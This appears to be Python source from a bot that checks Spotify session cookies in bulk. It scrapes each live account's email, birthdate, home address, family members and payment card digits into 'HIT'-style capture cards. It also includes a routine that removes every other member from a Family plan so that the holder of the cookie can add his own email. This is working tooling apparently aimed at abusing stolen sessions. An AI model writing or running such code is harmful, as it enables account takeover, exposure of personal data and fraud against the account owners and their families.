    if "family_address" not in out:
        # Strip <script> contents first (see _parse_overview_html):
        # the __NEXT_DATA__ JSON would otherwise pollute the
        # labelled-text search.
        text = _strip_tags(re.sub(
            r"<script[^>]*>.*?</script>", " ", html,
            flags=re.S | re.I))
        m = re.search(r"Address\s*:?\s*([A-Za-z0-9 ,.\-#]+)",
                      text, re.I)
        if m and len(m.group(1).strip()) >= 5:
            out["family_address"] = m.group(1).strip()[:200]
    return out


def _parse_duo_html(html):
    """Duo invite link + address from the duo page HTML."""
    if not html or _is_login_page(html):
        return {}
    out = {}
    m = _INVITE_RE.search(html)
    if m:
        out["duo_invite_link"] = m.group(0)
    family = _parse_family_html(html)
    if family.get("family_address"):
        out["duo_address"] = family["family_address"]
    return out


def _parse_home_hub_data(data):
    """Family capture + CSRF token from a home-hub page's __NEXT_DATA__.

    The home-hub page (the iframe the family/duo account page
    embeds) carries props.pageProps.homeHubData:
      {name, planType, maxCapacity, inviteToken, address, homeId,
       members: [{id, name, username, country, isLoggedInUser,
                  isMaster, isChildAccount, ...}],
       userCountry, permissions: {planHasFreeSlots, ...}, ...}
    and props.csrfToken (the x-csrf-token for the remove-member
    API). The invite link is built from the token:
    https://www.spotify.com/family/join/invite/<token>/ (duo:
    .../duo/invite/<token>/). The account holder's role is the
    role of the member with isLoggedInUser True (Owner when
    isMaster, else Member). Free slots = maxCapacity -
    len(members), rendered "free/total". Each detailed member
    carries member_id (the UUID the remove-member API needs)
    alongside user_id (the Spotify username).
    Returns (fields, csrf_token). Never raises. PROVEN LIVE
    2026-12-07 on a Premium Family account (4 members, 2 free
    slots of 6, 15-char invite token).
    """
    fields = {}
    csrf_token = None
    if not isinstance(data, dict):
        return fields, csrf_token
    props = data.get("props") if isinstance(data.get("props"), dict) else {}
    token = props.get("csrfToken")
    if isinstance(token, str) and token.strip():
        csrf_token = token.strip()
    page = props.get("pageProps") if isinstance(
        props.get("pageProps"), dict) else {}
    hub = page.get("homeHubData") if isinstance(
        page.get("homeHubData"), dict) else {}
    if not hub:
        return fields, csrf_token
    plan_type = hub.get("planType")
    if isinstance(plan_type, str) and plan_type.strip():
        fields["family_plan_type"] = plan_type.strip()
    invite_token = hub.get("inviteToken")
    if isinstance(invite_token, str) and invite_token.strip():
        tok = invite_token.strip()
        if "duo" in str(plan_type or "").lower():
            fields["duo_invite_link"] = (
                "https://www.spotify.com/duo/invite/%s/" % tok)
        else:
            fields["family_invite_link"] = (
                "https://www.spotify.com/family/join/invite/%s/"
                % tok)
    address = hub.get("address")
    if isinstance(address, str) and address.strip():
        fields["family_address"] = address.strip()[:200]
    home_id = hub.get("homeId")
    if isinstance(home_id, str) and home_id.strip():
        fields["family_home_id"] = home_id.strip()
    country = hub.get("userCountry")
    if isinstance(country, str) and country.strip():
        fields["family_user_country"] = country.strip().upper()
    total = hub.get("maxCapacity")
    if isinstance(total, int) and total > 0:
        fields["family_slots_total"] = total
    perms = hub.get("permissions") if isinstance(
        hub.get("permissions"), dict) else {}
    if isinstance(perms.get("planHasFreeSlots"), bool):
        fields["family_has_free_slots"] = perms["planHasFreeSlots"]
    members = hub.get("members")
    if isinstance(members, list) and members:
        names = []
        detailed = []
        for member in members:
            if not isinstance(member, dict):
                continue
            name = member.get("name")
            if not isinstance(name, str) or not name.strip():
                continue
            name = name.strip()
            names.append(name)
            username = member.get("username")
            uid = (str(username).strip()
                   if isinstance(username, str) and username.strip()
                   else None)
            mid = member.get("id")
            mid = (str(mid).strip()
                   if isinstance(mid, str) and mid.strip() else None)
            is_master = member.get("isMaster") is True
            entry = {"name": name,
                     "role": "Owner" if is_master else "Member"}
            if uid:
                entry["user_id"] = uid
            if mid:
                entry["member_id"] = mid
            if isinstance(member.get("country"), str) \
                    and member["country"].strip():
                entry["country"] = member["country"].strip().upper()
            if member.get("isChildAccount") is True:
                entry["is_child"] = True
            if member.get("isLoggedInUser") is True:
                entry["is_logged_in_user"] = True
            detailed.append(entry)
        if names:
            fields["family_members"] = names
        if detailed:
            fields["family_members_detailed"] = detailed
            fields["family_slots_used"] = len(detailed)
            if isinstance(fields.get("family_slots_total"), int):
                fields["family_free_slots"] = "%d/%d" % (
                    fields["family_slots_total"] - len(detailed),
                    fields["family_slots_total"])
            # Role of this account: the logged-in member.
            for entry in detailed:
                if entry.get("is_logged_in_user"):
                    fields["family_role"] = entry["role"]
                    break
            else:
                for entry in detailed:
                    if entry.get("role") == "Owner":
                        fields["family_role"] = "Owner"
                        break
    return fields, csrf_token


def fetch_home_hub_page(cookies, request_fn=None, plan="family"):
    """GET the home-hub page and parse its __NEXT_DATA__.

    Returns (fields, csrf_token) — fields is the family capture
    (see _parse_home_hub_data), csrf_token the x-csrf-token for
    the remove-member API (None when the page did not carry one).
    ``plan`` is "family" or "duo". Returns ({}, None) on any
    failure. Never raises.
    """
    req = request_fn or _default_request
    url = (HOME_HUB_DUO_URL
           if str(plan or "").lower() == "duo" else HOME_HUB_URL)
    try:
        resp = req(cookies, "GET", url, None)
    except Exception:  # noqa: BLE001
        return {}, None
    if not resp or resp.get("error") or resp.get("status") != 200:
        return {}, None
    data = _next_data_json(resp.get("text") or "")
    if not isinstance(data, dict):
        return {}, None
    return _parse_home_hub_data(data)


def fetch_family_details(cookies, request_fn=None, plan_name=None,
                         username=None):
    """Family/Duo capture from the home-hub app (primary), with
    the legacy family/duo account page as fallback.

    The home-hub page is where the real data lives (members with
    IDs + roles, invite link, address, slots — see
    _parse_home_hub_data). The legacy page's __NEXT_DATA__ now
    carries only planName, so the fallback rarely yields
    anything; it is kept for older page structures and for the
    existing tests that fake the legacy page. ``username`` is
    this account's user ID (used by the legacy parser to mark
    the account holder's role). Returns the parsed fields ({} on
    any failure). Only call for Family/Duo plans — other plans
    have no family home. Never raises.
    """
    req = request_fn or _default_request
    plan = ("duo" if plan_name
            and "duo" in str(plan_name).lower() else "family")
    out = {}
    try:
        fields, _csrf = fetch_home_hub_page(cookies, req, plan=plan)
    except Exception:  # noqa: BLE001
        fields = {}
    out.update(fields)
    if not out:
        try:
            resp = req(cookies, "GET", FAMILY_URL, None)
        except Exception:  # noqa: BLE001
            resp = None
        if resp and not resp.get("error") and resp.get("status") == 200:
            out.update(_parse_family_html(resp.get("text") or "",
                                          username=username))
        if plan == "duo":
            try:
                resp = req(cookies, "GET", DUO_URL, None)
            except Exception:  # noqa: BLE001
                resp = None
            if resp and not resp.get("error") \
                    and resp.get("status") == 200:
                out.update(_parse_duo_html(resp.get("text") or ""))
    return out


def remove_family_member(cookies, member_id, csrf_token,
                         request_fn=None):
    """DELETE one member from the Family plan (owner action).

    DELETE /api/family/remove-member/{memberId}/ with the
    x-csrf-token header. The server rotates the token in the
    x-csrf-token response header — on a 401 the call is retried
    ONCE with the fresh token from the 401 response (mirrors
    the home-hub app's fetchWithToken wrapper). Returns
    {"ok", "status", "error", "csrf_token"} where csrf_token is
    the freshest token seen (for the next removal). Never raises.
    PROVEN LIVE 2026-12-07: a DELETE with a fake member ID
    returns HTTP 200 {} with x-csrf-valid: true (idempotent
    no-op); a DELETE without the token returns 401.
    """
    req = request_fn or _default_request
    if not member_id or not csrf_token:
        return {"ok": False, "status": None,
                "error": "missing member id or csrf token",
                "csrf_token": csrf_token}
    url = REMOVE_MEMBER_URL % str(member_id)
    token = csrf_token
    headers = {"accept": "application/json",
               "referer": "https://www.spotify.com/us/family/"
                          "home-hub/?e=p",
               "x-csrf-token": token}
    for attempt in (1, 2):
        try:
            resp = req(cookies, "DELETE", url,
                       {"headers": dict(headers)})
        except Exception as exc:  # noqa: BLE001
            return {"ok": False, "status": None,
                    "error": type(exc).__name__, "csrf_token": token}
        fresh = None
        for key, value in (resp.get("headers") or {}).items():
            if str(key).lower() == "x-csrf-token" and value:
                fresh = str(value)
                break
        if fresh:
            token = fresh
        status = resp.get("status")
        if status in (200, 204):
            return {"ok": True, "status": status, "error": None,
                    "csrf_token": token}
        if status == 401 and attempt == 1 and fresh:
            # Token rotated — retry once with the fresh token.
            headers = dict(headers)
            headers["x-csrf-token"] = fresh
            continue
        return {"ok": False, "status": status,
                "error": "remove failed (HTTP %s)" % status,
                "csrf_token": token}
    return {"ok": False, "status": None, "error": "remove failed",
            "csrf_token": token}


def clear_family_members(cookies, request_fn=None, plan="family"):
    """Remove every member except the logged-in account from a
    Family plan (owner action), then re-read the plan.

    Only the plan OWNER can remove members: when the logged-in
    account is not the owner (family_role != "Owner") nothing
    is attempted and the result carries error "not_owner".
    Each removal is a DELETE /api/family/remove-member/{id}/
    with the rotating CSRF token (see remove_family_member).
    After the removals the home-hub page is re-fetched so the
    result reports the real final state: remaining members,
    free slots and the invite link (the link is what the user
    needs to put his own email in afterwards). Returns a result
    dict — ok, removed [{name, user_id, member_id}], failed
    [...], members_before, the family_* fields of the final
    state, error. Never raises.
    """
    req = request_fn or _default_request
    fields, csrf_token = fetch_home_hub_page(cookies, req, plan=plan)
    if not fields or not fields.get("family_members_detailed"):
        return {"ok": False, "removed": [], "failed": [],
                "members_before": [],
                "error": "family data unavailable"}
    if fields.get("family_role") != "Owner":
        return {"ok": False, "removed": [], "failed": [],
                "members_before": fields.get("family_members") or [],
                "error": "not_owner"}
    if not csrf_token:
        return {"ok": False, "removed": [], "failed": [],
                "members_before": fields.get("family_members") or [],
                "error": "no csrf token"}
    detailed = fields.get("family_members_detailed") or []
    targets = [m for m in detailed
               if isinstance(m, dict)
               and not m.get("is_logged_in_user")
               and m.get("member_id")]
    if not any(isinstance(m, dict) and m.get("is_logged_in_user")
               for m in detailed):
        # No member is marked as the logged-in user — fall back
        # to removing every non-owner member.
        targets = [m for m in detailed
                   if isinstance(m, dict)
                   and str(m.get("role") or "").lower() != "owner"
                   and m.get("member_id")]
    removed = []
    failed = []
    token = csrf_token
    for member in targets:
        res = remove_family_member(cookies, member.get("member_id"),
                                   token, req)
        token = res.get("csrf_token") or token
        entry = {"name": member.get("name"),
                 "user_id": member.get("user_id"),
                 "member_id": member.get("member_id")}
        if res.get("ok"):
            removed.append(entry)
        else:
            entry["error"] = res.get("error")
            failed.append(entry)
    # Re-read the plan for the real final state.
    final, _fresh = fetch_home_hub_page(cookies, req, plan=plan)
    if not final:
        # Final re-read failed — synthesize from the outcome.
        remaining = [m for m in detailed
                     if isinstance(m, dict)
                     and m.get("member_id") not in
                     {r.get("member_id") for r in removed}]
        final = {"family_members": [m.get("name") for m in remaining
                                    if m.get("name")],
                 "family_members_detailed": remaining,
                 "family_slots_used": len(remaining)}
        total = fields.get("family_slots_total")
        if isinstance(total, int):
            final["family_slots_total"] = total
            final["family_free_slots"] = "%d/%d" % (
                total - len(remaining), total)
        for key in ("family_invite_link", "family_address",
                    "family_role", "family_home_id",
                    "family_user_country", "family_plan_type",
                    "family_has_free_slots"):
            if fields.get(key) is not None:
                final[key] = fields[key]
    out = {"ok": not failed,
           "removed": removed,
           "failed": failed,
           "members_before": fields.get("family_members") or [],
           "error": None if not failed else "some removals failed"}
    out.update(final)
    return out


def fetch_subscription_details(cookies, request_fn=None):
    """Subscription status from the payment-methods page.

    GET /us/account/payment-methods/ — its __NEXT_DATA__ carries
    subscriptionsResult.subscriptions[0]: productName, addonNames,
    billingSubtitle, paymentMethod {title, label}, billingType,
    isCancelled. Only isCancelled + billingType are new (the rest
    duplicates the PlanCard); the payment method is returned as
    subscription_payment_method so the caller can fill it only
    when the overview did not provide one. Returns the parsed
    fields ({} on any failure). Never raises. PROVEN LIVE
    2026-12-07.
    """
    req = request_fn or _default_request
    try:
        resp = req(cookies, "GET", PAYMENT_METHODS_URL, None)
    except Exception:  # noqa: BLE001
        return {}
    if not resp or resp.get("error") or resp.get("status") != 200:
        return {}
    data = _next_data_json(resp.get("text") or "")
    if not isinstance(data, dict):
        return {}
    try:
        page = data.get("props", {}).get("pageProps", {})
        result = page.get("subscriptionsResult") or {}
        subs = result.get("subscriptions") or []
    except Exception:  # noqa: BLE001
        return {}
    if not isinstance(subs, list) or not subs:
        return {}
    sub = subs[0]
    if not isinstance(sub, dict):
        return {}
    out = {}
    if isinstance(sub.get("productName"), str) \
            and sub["productName"].strip():
        out["subscription_product"] = sub["productName"].strip()
    if isinstance(sub.get("billingSubtitle"), str) \
            and sub["billingSubtitle"].strip():
        out["subscription_billing"] = sub["billingSubtitle"].strip()
    if isinstance(sub.get("billingType"), str) \
            and sub["billingType"].strip():
        out["subscription_billing_type"] = sub["billingType"].strip()
    if isinstance(sub.get("subscriptionTrackId"), str) \
            and sub["subscriptionTrackId"].strip():
        out["subscription_track_id"] = sub[
            "subscriptionTrackId"].strip()
    if isinstance(sub.get("isCancelled"), bool):
        out["subscription_cancelled"] = sub["isCancelled"]
    addons = sub.get("addonNames")
    if isinstance(addons, list):
        names = [str(a).strip() for a in addons
                 if isinstance(a, str) and a.strip()]
        if names:
            out["plan_addons"] = names
    method = sub.get("paymentMethod") if isinstance(
        sub.get("paymentMethod"), dict) else {}
    title = method.get("title")
    label = method.get("label")
    if isinstance(title, str) and title.strip() \
            and isinstance(label, str) and label.strip():
        # label is "••• 1434 | 01/30" — combine with the brand.
        out["subscription_payment_method"] = (
            "%s %s" % (title.strip(), label.strip()))[:60]
    return out


def _enrich_capture(capture, cookies, token, request_fn=None):
    """Best-effort enrichment for a live session: product_state,
    overview page (plan name / billing / payment), subscription
    status, then the family/duo pages when the plan is
    Family/Duo. Never raises and never changes the alive verdict
    — fields stay None when a page/endpoint does not expose them.
    """
    try:
        capture.update(fetch_product_state(token, request_fn))
    except Exception:  # noqa: BLE001
        pass
    try:
        overview = fetch_overview(cookies, request_fn)
    except Exception:  # noqa: BLE001
        overview = {}
    capture.update(overview)
    try:
        sub_details = fetch_subscription_details(cookies, request_fn)
    except Exception:  # noqa: BLE001
        sub_details = {}
    if sub_details:
        pm = sub_details.pop("subscription_payment_method", None)
        if pm and not capture.get("payment_method"):
            capture["payment_method"] = pm
        capture.update(sub_details)
    try:
        capture.update(fetch_connected_apps(cookies, request_fn))
    except Exception:  # noqa: BLE001
        pass
    try:
        capture.update(fetch_notification_locale(cookies, request_fn))
    except Exception:  # noqa: BLE001
        pass
    if not capture.get("family_members") \
            and capture.get("facepile_members"):
        capture["family_members"] = capture["facepile_members"]
    plan_name = capture.get("plan_name") or ""
    if ("family" in str(plan_name).lower()
            or "duo" in str(plan_name).lower()) \
            and not capture.get("family_invite_link") \
            and not capture.get("family_members"):
        # The www-alive path in fetch_spotify_capture already
        # fetches the family page when it can — this is only
        # the retry for accounts whose overview did not carry
        # the plan name.
        try:
            capture.update(fetch_family_details(
                cookies, request_fn, plan_name=plan_name,
                username=capture.get("user_id")))
        except Exception:  # noqa: BLE001
            pass


def check_spotify_session(cookies, request_fn=None):
    """Is this Spotify session usable?

    Returns {"alive", "detail", "capture", "verdict"}. Alive
    means EITHER the www.spotify.com session is logged in (the
    account overview page renders for this user — the liveness
    gate since 2026-12-07, because /api/token returns HTTP 400
    for cookies whose www session is still alive) OR a
    non-anonymous token was minted AND /v1/me returned 200
    (the token fallback, for sessions whose www page is a
    login page). The verdict is "alive" | "cookie_expired" |
    "blocked" | "failed" — carried through so callers never
    have to guess it back from the detail string.
    """
    capture, token_res = fetch_spotify_capture(
        cookies, request_fn=request_fn)
    if capture.get("www_alive"):
        return {"alive": True,
                "detail": "www session alive — the account "
                          "overview page is logged in",
                "capture": capture, "verdict": "alive"}
    if token_res.get("ok") and capture.get("email"):
        return {"alive": True, "detail": "session alive",
                "capture": capture, "verdict": "alive"}
    return {"alive": False,
            "detail": token_res.get("detail") or "session check failed",
            "capture": capture,
            "verdict": token_res.get("verdict") or "failed"}


def check_one_account(cookies, request_fn=None):
    """Check ONE Spotify account (session + full capture).

    Returns {"ok", "verdict", "detail", "account"} where verdict
    is "alive" | "cookie_expired" | "blocked" | "failed".
    """
    session = check_spotify_session(cookies, request_fn=request_fn)
    account = dict(session.get("capture") or {})
    if session.get("alive"):
        return {"ok": True, "verdict": "alive",
                "detail": session.get("detail") or "session alive",
                "account": account}
    detail = session.get("detail") or "session dead"
    verdict = session.get("verdict")
    if verdict not in ("alive", "cookie_expired", "blocked",
                       "failed"):
        # Fallback: derive from the detail string (legacy path).
        if "blocked" in detail:
            verdict = "blocked"
        elif "expired" in detail or "anonymous" in detail:
            verdict = "cookie_expired"
        else:
            verdict = "failed"
    return {"ok": False, "verdict": verdict, "detail": detail,
            "account": account}


def check_accounts(accounts, progress_cb=None, check_fn=None):
    """Check the loaded Spotify accounts, one by one.

    ``accounts`` is a list of {"cookies": {...}, "capture": {...}}.
    ``progress_cb`` is called as ``progress_cb(done, total, label)``
    before each check. Returns {"results", "tried", "total"} where
    each result is check_one_account's dict merged with the loaded
    capture. No account is "consumed" here — a check is read-only.
    """
    accounts = list(accounts or [])
    total = len(accounts)
    check = check_fn or check_one_account
    results = []
    for idx, acc in enumerate(accounts, start=1):
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("account_id")
                 or "account %d" % idx)
        if progress_cb is not None:
            try:
                progress_cb(idx, total, label)
            except Exception:
                pass
        res = check(acc.get("cookies") or {})
        merged = dict(capture or {})
        merged.update(res.get("account") or {})
        res = dict(res)
        res["account"] = merged
        results.append(res)
    return {"results": results, "tried": len(results), "total": total}


# ---------------------------------------------------------------- format
def _fmt(value, default="—"):
    if value is None or value == "":
        return default
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def _fmt_yes_no(value):
    """A bool as "yes"/"no", "—" when unknown."""
    if value is True:
        return "yes"
    if value is False:
        return "no"
    return "—"


def _join_list(value):
    """A list of names as one comma-separated string, None when empty."""
    if isinstance(value, (list, tuple)):
        items = [str(v).strip() for v in value
                 if str(v).strip()]
        if items:
            return ", ".join(items)
    return None


def format_spotify_success(account):
    """Success reply: full capture for one live Spotify account (HTML).

    Same spirit as the Max/Netflix HIT blocks: every field the
    account exposes, "—" for anything not exposed. The raw cookie
    / access token is NEVER printed here. Plan name / next
    billing / payment come from the account overview page and
    family details from the family page (see the enrichment
    section in the module docstring — those are best-effort and
    stay "—" when the page does not expose them).
    """
    account = account or {}
    plan = account.get("plan")
    rows = [
        ("Email", _fmt(account.get("email"))),
        ("Display Name", _fmt(account.get("display_name"))),
        ("User ID", _fmt(account.get("user_id"))),
        ("Country", _fmt(account.get("country"))),
        ("Gender", _fmt(account.get("gender"))),
        ("Birthdate", _fmt(account.get("birthdate"))),
        ("Third-party email",
         _fmt_yes_no(account.get("third_party_email"))),
        ("Email collected",
         _fmt_yes_no(account.get("email_collected"))),
        ("Password required on email change",
         _fmt_yes_no(account.get(
             "password_required_on_email_change"))),
        ("Notification locale",
         _fmt(account.get("notification_locale"))),
        ("Profile", _fmt(account.get("profile_url"))),
        ("Plan", _fmt(plan)),
        ("Product", _fmt(account.get("product"))),
        ("Subscription", _fmt(account.get("subscription"))),
        ("Followers", _fmt(account.get("followers"))),
        ("Explicit filter", _fmt(account.get("explicit_content"))),
        ("Images", _fmt(account.get("images"))),
        ("Locale", _fmt(account.get("preferred_locale"))),
        ("Status", _fmt(account.get("status"))),
    ]
    sections = [{"header": "Account", "rows": rows,
                 "slot": "user", "fallback": "👤"}]
    plan_rows = [
        ("Plan name", _fmt(account.get("plan_name"))),
        ("Next billing", _fmt(next_billing_display(account))),
        ("Payment", _fmt(account.get("payment_method"))),
        ("Add-ons", _fmt(_join_list(account.get("plan_addons")))),
        ("Cancelled",
         _fmt_yes_no(account.get("subscription_cancelled"))),
        ("Billing type", _fmt(account.get("subscription_billing_type"))),
        ("Subscription ID",
         _fmt(account.get("subscription_track_id"))),
    ] + [(label, _fmt(value)) for label, value
         in classify.derived_rows(
             dict(account,
                  expiry=account.get("next_billing")))]
    if any(account.get(k) for k in
           ("plan_name", "next_billing", "billing_amount",
            "payment_method", "plan_addons",
            "subscription_cancelled", "subscription_billing_type",
            "subscription_track_id")):
        sections.append({"header": "Plan", "rows": plan_rows,
                         "slot": "card", "fallback": "💳"})
    linked_rows = [
        ("Connected apps",
         _fmt(_join_list(account.get("connected_apps")))),
        ("Samsung account",
         _fmt_yes_no(account.get("has_samsung_account"))),
        ("Managed accounts",
         _fmt(_join_list(account.get("managed_accounts")))),
    ]
    if any(account.get(k) for k in
           ("connected_apps", "connected_apps_detailed",
            "has_samsung_account", "managed_accounts")):
        sections.append({"header": "Linked", "rows": linked_rows,
                         "slot": "link", "fallback": "🔗"})
    family_rows = [
        ("Invite link", _fmt(account.get("family_invite_link"))),
        ("Address", _fmt(account.get("family_address"))),
        ("Role", _fmt(account.get("family_role"))),
        ("Free slots", _fmt(
            account.get("family_free_slots")
            or family_free_slots_display(account))),
        ("Members", _fmt(format_family_members(account))),
        ("Slots", _fmt(
            "%s/%s" % (account.get("family_slots_used"),
                       account.get("family_slots_total"))
            if account.get("family_slots_used") is not None
            else None)),
        ("Duo invite", _fmt(account.get("duo_invite_link"))),
        ("Duo address", _fmt(account.get("duo_address"))),
    ]
    # Removal outcome rows only when a removal was attempted.
    if account.get("family_members_before") \
            or account.get("family_members_removed") \
            or account.get("family_removal_error"):
        family_rows.extend([
            ("Members before",
             _fmt(_join_list(account.get("family_members_before")))),
            ("Removed",
             _fmt(_join_list(account.get("family_members_removed")))),
            ("Removal error",
             _fmt(account.get("family_removal_error"))),
        ])
    if any(account.get(k) for k in
           ("family_invite_link", "family_address",
            "family_members", "family_members_detailed",
            "family_role", "family_free_slots",
            "family_members_before", "family_members_removed",
            "duo_invite_link", "duo_address")):
        sections.append({"header": "Family", "rows": family_rows,
                         "slot": "family", "fallback": "👪"})
    text = uiformat.capture_card(
        "Spotify session alive!",
        sections,
        title_slot="spotify", title_fallback="🎵")
    extra = []
    if plan == "Premium":
        extra.append("Premium: yes (product=premium)")
    elif plan == "Free":
        extra.append("Premium: no (product=free)")
    if not account.get("plan_name"):
        extra.append("")
        extra.append("ℹ️ The plan name / next billing / payment "
                     "come from the account overview page — if "
                     "they show —, the page did not expose them "
                     "for this session.")
    if extra:
        text = text + "\n" + "\n".join(extra)
    return text


def format_spotify_failure(verdict, detail):
    """Failure reply: what went wrong and what to do next (HTML)."""
    if verdict == "cookie_expired":
        return (
            "<b>%s Spotify check failed — session expired.</b>\n\n"
            "%s\n\n"
            "The session is dead: the www.spotify.com account "
            "page shows the login screen AND the web-player "
            "token endpoint rejects the cookie.\n"
            "Re-export a FRESH Spotify session from your browser\n"
            "(stay logged in — do not log out, or the cookie is\n"
            "invalidated) and send the file again."
            % (uiformat.pe("error", "❌"), detail or ""))
    if verdict == "blocked":
        return (
            "<b>%s Spotify check blocked here.</b>\n\n"
            "%s\n\n"
            "This is an infra/proxy block on the token endpoint,\n"
            "not proof the cookie is dead. Retry later or from a\n"
            "network without that block."
            % (uiformat.pe("error", "❌"), detail or ""))
    if verdict == "no_accounts":
        return (
            "<b>%s No valid Spotify accounts loaded.</b>\n\n"
            "Send a Spotify cookie file first (it must contain the\n"
            "sp_dc cookie) so I have a session to check."
            % uiformat.pe("error", "❌"))
    return (
        "<b>%s Spotify check failed.</b>\n\n"
        "%s\n\n"
        "Try again with a fresh cookie export."
        % (uiformat.pe("error", "❌"),
           detail or "no success signal"))
